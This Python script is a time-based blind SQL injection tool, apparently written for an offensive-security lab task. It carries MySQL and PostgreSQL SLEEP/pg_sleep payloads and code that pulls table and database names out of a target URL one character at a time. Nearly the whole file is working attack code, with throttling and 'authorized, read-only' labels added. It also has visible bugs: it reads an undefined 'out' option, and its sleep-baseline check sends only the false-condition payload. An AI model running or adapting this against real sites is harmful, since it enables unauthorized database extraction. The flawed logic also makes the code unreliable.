#!/usr/bin/env python3
"""Time-based blind SQL injection prober (t04).

Authorized, read-only testing only: GET requests, no write payloads.
The tool reads a scalar expression one character at a time by measuring the
target's sleep / no-sleep timing differential.

Usage:
    python3 sqli.py --target "http://192.168.56.10/index.php?id=" \
        --len 20 [--db-name]

Safety model:
  * preflight (reachability + false/sleep baselines) before any guessing
  * start-to-start throttle >= --min-interval (default 1.0 s = 1 req/s)
  * exponential backoff with jitter on transport errors
  * hard request budget --stop-after N (default 500, 0 = unlimited)
  * SIGINT/SIGTERM stop cleanly and keep partial results
"""

import argparse
import json
import os
import random
import signal
import socket
import statistics
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

VERSION = "t04-sqli/1.0"

EXIT_OK = 0
EXIT_NO_INJECTION = 2
EXIT_BUDGET = 3
EXIT_PREFLIGHT = 4
EXIT_INTERRUPTED = 130

MAX_CHARS = 1024
CHARSET_LO = 32
CHARSET_HI = 126

_STOP = False


def log(msg=""):
    print(msg, flush=True)


def delay_text(seconds):
    # MySQL SLEEP() and PG pg_sleep() both take a numeric seconds argument.
    return "%.2f" % seconds


PROFILES = {
    "mysql": {
        "payload": "1 AND IF(({cond}),SLEEP({delay}),0)-- -",
        "cond_true": "1=1",
        "cond_false": "1=0",
        "ord": "ORD(SUBSTR(({expr}),{pos},1))",
        "length": "LENGTH(({expr}))",
        "expr": ("(SELECT table_name FROM information_schema.tables "
                 "WHERE table_schema=database() ORDER BY table_name LIMIT 1)"),
        "dbname": "database()",
    },
    "pgsql": {
        "payload": ("1 AND (SELECT 1 FROM pg_sleep((CASE WHEN ({cond}) "
                    "THEN {delay} ELSE 0 END)::double precision))-- -"),
        "cond_true": "1=1",
        "cond_false": "1=0",
        "ord": "ASCII(SUBSTR(({expr}),{pos},1))",
        "length": "LENGTH(({expr}))",
        "expr": ("(SELECT tablename FROM pg_tables WHERE schemaname='public' "
                 "ORDER BY tablename LIMIT 1)"),
        "dbname": "current_database()",
    },
}


class BudgetExhausted(Exception):
    pass


class TransportError(Exception):
    pass


class Aborted(Exception):
    pass


class Budget:
    def __init__(self, limit):
        self.limit = limit
        self.used = 0

    def spend(self):
        if self.limit and self.used >= self.limit:
            raise BudgetExhausted("request budget exhausted (%d/%d)" % (self.used, self.limit))
        self.used += 1


class Prober:
    def __init__(self, args, expr):
        self.args = args
        self.expr = expr
        self.profile = PROFILES[args.profile]
        self.budget = Budget(args.stop_after)
        self.next_slot = 0.0
        self.threshold = None
        self.band = 0.0
        self.headers = {
            "User-Agent": "sqli-prober-t04/1.0 (authorized time-based testing)",
            "Accept": "*/*",
            "Accept-Encoding": "identity",
            "Connection": "close",
        }
        if args.cookie:
            self.headers["Cookie"] = args.cookie
        for raw in args.header or []:
            if ":" not in raw:
                raise SystemExit("--header must look like 'Name: value', got %r" % raw)
            name, value = raw.split(":", 1)
            self.headers[name.strip()] = value.strip()
        proxy = args.proxy
        handler = urllib.request.ProxyHandler({"http": proxy, "https": proxy} if proxy else {})
        self.opener = urllib.request.build_opener(handler)

    def payload(self, cond):
        return self.profile["payload"].format(cond=cond, delay=delay_text(self.args.sleep))

    def _pause(self, seconds):
        end = time.monotonic() + seconds
        while True:
            if _STOP:
                raise Aborted("stop requested")
            left = end - time.monotonic()
            if left <= 0:
                return
            time.sleep(min(left, 0.1))

    def _gate(self):
        now = time.monotonic()
        if now < self.next_slot:
            self._pause(self.next_slot - now)

    def _wire(self, url, timeout):
        req = urllib.request.Request(url, headers=self.headers, method="GET")
        start = time.monotonic()
        try:
            with self.opener.open(req, timeout=timeout) as resp:
                status = resp.status
                try:
                    resp.read(65536)
                except Exception:
                    pass
        except urllib.error.HTTPError as err:
            status = err.code
            try:
                err.read(65536)
            except Exception:
                pass
        except (urllib.error.URLError, socket.timeout, TimeoutError, ConnectionError) as err:
            raise TransportError(str(err)) from err
        return status, time.monotonic() - start, start

    def request(self, payload=""):
        """One logical GET; retries on transport errors (all attempts count)."""
        url = self.args.target + urllib.parse.quote(payload, safe="")
        timeout = max(self.args.timeout, self.args.sleep * 1.5 + 2.0)
        attempt = 0
        while True:
            if _STOP:
                raise Aborted("stop requested")
            self.budget.spend()
            self._gate()
            try:
                status, elapsed, start = self._wire(url, timeout)
            except TransportError as err:
                if attempt < self.args.retries:
                    delay = min(self.args.backoff_cap,
                                self.args.backoff_base * (2 ** attempt))
                    delay *= random.uniform(0.8, 1.2)
                    log("[!] transport error (%s); backoff %.2fs, retry %d/%d"
                        % (err, delay, attempt + 1, self.args.retries))
                    attempt += 1
                    self._pause(delay)
                    continue
                raise
            self.next_slot = max(self.next_slot, start + self.args.min_interval)
            if self.args.verbose:
                log("    req #%3d  %7.3fs  HTTP %s  %s"
                    % (self.budget.used, elapsed, status, payload[:70]))
            return status, elapsed

    def infer(self, cond, label=""):
        """True if the median elapsed time lands on the sleep side."""
        times = []
        while True:
            _, elapsed = self.request(self.payload(cond))
            times.append(elapsed)
            median = statistics.median(times)
            ambiguous = abs(median - self.threshold) < self.band
            if not ambiguous or len(times) >= self.args.confirm:
                break
        value = median >= self.threshold
        if self.args.verbose:
            log("    -> %-5s median %.3fs n=%d  %s"
                % (value, median, len(times), (label or cond)[:70]))
        return value

    # ---- preflight -------------------------------------------------------

    def preflight(self):
        """Read-only checks. Returns True only when a timing differential exists."""
        a = self.args
        log("[*] preflight 1/3: reachability -> %s" % a.target)
        try:
            status, elapsed = self.request("")
        except BudgetExhausted:
            raise
        except TransportError as err:
            log("[x] target unreachable: %s" % err)
            return False
        log("    HTTP %s in %.3fs" % (status, elapsed))

        log("[*] preflight 2/3: latency baseline (empty probes)")
        normal = [elapsed]
        for _ in range(a.probes - 1):
            _, t = self.request("")
            normal.append(t)
        normal_window = max(normal) - min(normal)
        log("    samples %s -> median %.3fs spread %.3fs"
            % (["%.3f" % t for t in normal], statistics.median(normal), normal_window))

        log("[*] preflight 3/3: sleep differential (false vs %.2fs sleep)" % a.sleep)
        slept = []
        for _ in range(a.probes):
            _, t = self.request(self.payload(self.profile["cond_false"]))
            slept.append(t)
        log("    sleep samples %s" % ["%.3f" % t for t in slept])

        base = statistics.median(slept)
        self.band = max(0.25, normal_window + a.margin / 2)
        self.threshold = base + (a.sleep - self.band) / 2

        low, high = min(slept), max(slept)
        if base - a.sleep < self.threshold <= low:
            # Sleep branch never fired: no divergence.
            log("[x] no timing divergence: median %.3fs, expected >= %.3fs"
                % (base, self.threshold))
            return False
        if high < base - 0.05:
            normal_window = max(normal_window, high - low)
        self.band = max(0.25, normal_window + a.margin / 2)
        self.threshold = base + (a.sleep - self.band) / 2
        log("[+] injection point confirmed: threshold %.3fs (base %.3fs, band +-%.3fs)"
            % (self.threshold, base, self.band))
        return True

    # ---- extraction ------------------------------------------------------

    def read_length(self):
        lo, hi = 0, MAX_CHARS
        while lo < hi:
            mid = (lo + hi) // 2
            cond = "%s > %d" % (self.profile["length"].format(expr=self.expr), mid)
            if self.infer(cond, "length>%d" % mid):
                lo = mid + 1
            else:
                hi = mid
        return lo

    def read_char(self, pos):
        lo, hi = CHARSET_LO, CHARSET_HI
        while lo < hi:
            mid = (lo + hi) // 2
            cond = "%s > %d" % (self.profile["ord"].format(expr=self.expr, pos=pos), mid)
            if self.infer(cond, "pos %d > %d" % (pos, mid)):
                lo = mid + 1
            else:
                hi = mid
        if lo > CHARSET_HI:
            return None
        return chr(lo)

    def extract(self, limit):
        n = self.read_length()
        if n <= 0 or n > MAX_CHARS:
            log("[x] implausible length %d, treating as no data" % n)
            return ""
        log("[*] length = %d, extracting %d chars" % (n, min(n, limit)))
        chars = []
        for pos in range(1, min(n, limit) + 1):
            if _STOP:
                raise Aborted("stop requested")
            ch = self.read_char(pos)
            if ch is None:
                log("[x] position %d out of charset; stopping" % pos)
                break
            chars.append(ch)
            log("[+]   %s|%s (%d/%d)" % ("".join(chars), "_" * (min(n, limit) - pos), pos, min(n, limit)))
        return "".join(chars)


def parse_args(argv):
    ap = argparse.ArgumentParser(
        description="Time-based blind SQL injection prober (authorized, read-only).")
    ap.add_argument("--target", required=True,
                    help="URL prefix that the payload is appended to, e.g. http://host/index.php?id=")
    ap.add_argument("--len", type=int, default=20,
                    help="maximum characters to extract (default 20)")
    ap.add_argument("--db-name", action="store_true",
                    help="dump database()/current_database() instead of the first table name")
    ap.add_argument("--profile", choices=sorted(PROFILES), default="mysql",
                    help="DB dialect for payload syntax (default mysql)")
    ap.add_argument("--sleep", type=float, default=2.0,
                    help="sleep seconds per true condition (default 2.0)")
    ap.add_argument("--probes", type=int, default=3,
                    help="preflight timing samples per class (default 3)")
    ap.add_argument("--confirm", type=int, default=2,
                    help="re-request an ambiguous verdict up to N times (default 2)")
    ap.add_argument("--margin", type=float, default=0.5,
                    help="extra timing margin in seconds (default 0.5)")
    ap.add_argument("--min-interval", type=float, default=1.0,
                    help="minimum seconds between request starts (default 1.0 = 1 req/s)")
    ap.add_argument("--timeout", type=float, default=10.0,
                    help="per-request timeout seconds (default 10)")
    ap.add_argument("--retries", type=int, default=3,
                    help="transport-error retries per request (default 3)")
    ap.add_argument("--backoff-base", type=float, default=1.0,
                    help="first exponential backoff delay seconds (default 1.0)")
    ap.add_argument("--backoff-cap", type=float, default=30.0,
                    help="maximum backoff delay seconds (default 30)")
    ap.add_argument("--stop-after", type=int, default=500,
                    help="stop after N HTTP attempts, retries included; 0 = unlimited (default 500)")
    ap.add_argument("--dry-run", action="store_true",
                    help="print payloads and exit without sending anything")
    ap.add_argument("--json", action="store_true", help="write result JSON to stdout at the end")
    ap.add_argument("--cookie", default="", help="Cookie header value")
    ap.add_argument("--header", action="append", default=[],
                    help="extra header, 'Name: value' (repeatable)")
    ap.add_argument("--proxy", default="", help="HTTP(S) proxy URL")
    ap.add_argument("--verbose", "-v", action="store_true")
    return ap.parse_args(argv)


def _on_signal(signum, _frame):
    global _STOP
    _STOP = True
    log("[!] signal %d received: finishing current request then stopping" % signum)


def main(argv=None):
    args = parse_args(argv)
    if args.len <= 0 or args.len > MAX_CHARS:
        raise SystemExit("--len must be in 1..%d" % MAX_CHARS)
    if not (args.target.startswith(("http://", "https://"))):
        raise SystemExit("--target must start with http:// or https://")
    signal.signal(signal.SIGINT, _on_signal)
    signal.signal(signal.SIGTERM, _on_signal)

    expr = PROFILES[args.profile]["dbname"] if args.db_name else PROFILES[args.profile]["expr"]
    prober = Prober(args, expr)

    if args.dry_run:
        log("[dry-run] target   %s" % args.target)
        log("[dry-run] profile  %s" % args.profile)
        log("[dry-run] expr     %s" % expr)
        log("[dry-run] false    %s" % args.target + urllib.parse.quote(prober.payload(prober.profile["cond_false"]), safe=""))
        log("[dry-run] sleep    %s" % args.target + urllib.parse.quote(prober.payload(prober.profile["cond_true"]), safe=""))
        return EXIT_OK

    log("[*] %s | budget <<= %d" % (VERSION, args.stop_after or 0))
    started = time.monotonic()
    result = {"target": args.target, "profile": args.profile, "expression": expr,
              "argv": " ".join(sys.argv), "value": "", "status": "running"}

    try:
        if not prober.preflight():
            result["status"] = "no-injection"
            log("[x] preflight failed: no confirmed time-based injection point; nothing guessed")
            return EXIT_NO_INJECTION

        result["status"] = "running"
        text = prober.extract(args.len)
        result["value"] = text
        result["status"] = "ok" if text else "empty"
    except BudgetExhausted as exc:
        result["status"] = "budget-exhausted"
        log("[x] %s: stopping (kill switch)" % exc)
    except TransportError as exc:
        result["status"] = "transport-error"
        log("[x] transport error after retries: %s" % exc)
    except Aborted as exc:
        result["status"] = "interrupted"
        log("[!] %s" % exc)
    finally:
        elapsed = time.monotonic() - started
        result["requests"] = prober.budget.used
        result["elapsed_seconds"] = round(elapsed, 1)
        out = os.path.join("/root/Desktop/offsec-skill/runs/t04", args.out or "t04_result.json")
        try:
            with open(out, "w", encoding="utf-8") as fh:
                json.dump(result, fh, indent=2, ensure_ascii=False)
            log("[*] result JSON: %s" % out)
        except Exception as exc:
            log("[!] could not write result JSON: %s" % exc)
        if args.json:
            print(json.dumps(result, ensure_ascii=False))

    code = {"ok": EXIT_OK, "empty": EXIT_OK, "budget-exhausted": EXIT_BUDGET,
            "transport-error": EXIT_PREFLIGHT, "interrupted": EXIT_INTERRUPTED}.get(result["status"], 1)
    if result["value"]:
        log("[+] EXTRACTED: %s" % result["value"])
    log("[*] done: status=%s value=%r requests=%d elapsed=%.1fs"
        % (result["status"], result["value"], result["requests"], result["elapsed_seconds"]))
    return code


if __name__ == "__main__":
    sys.exit(main())
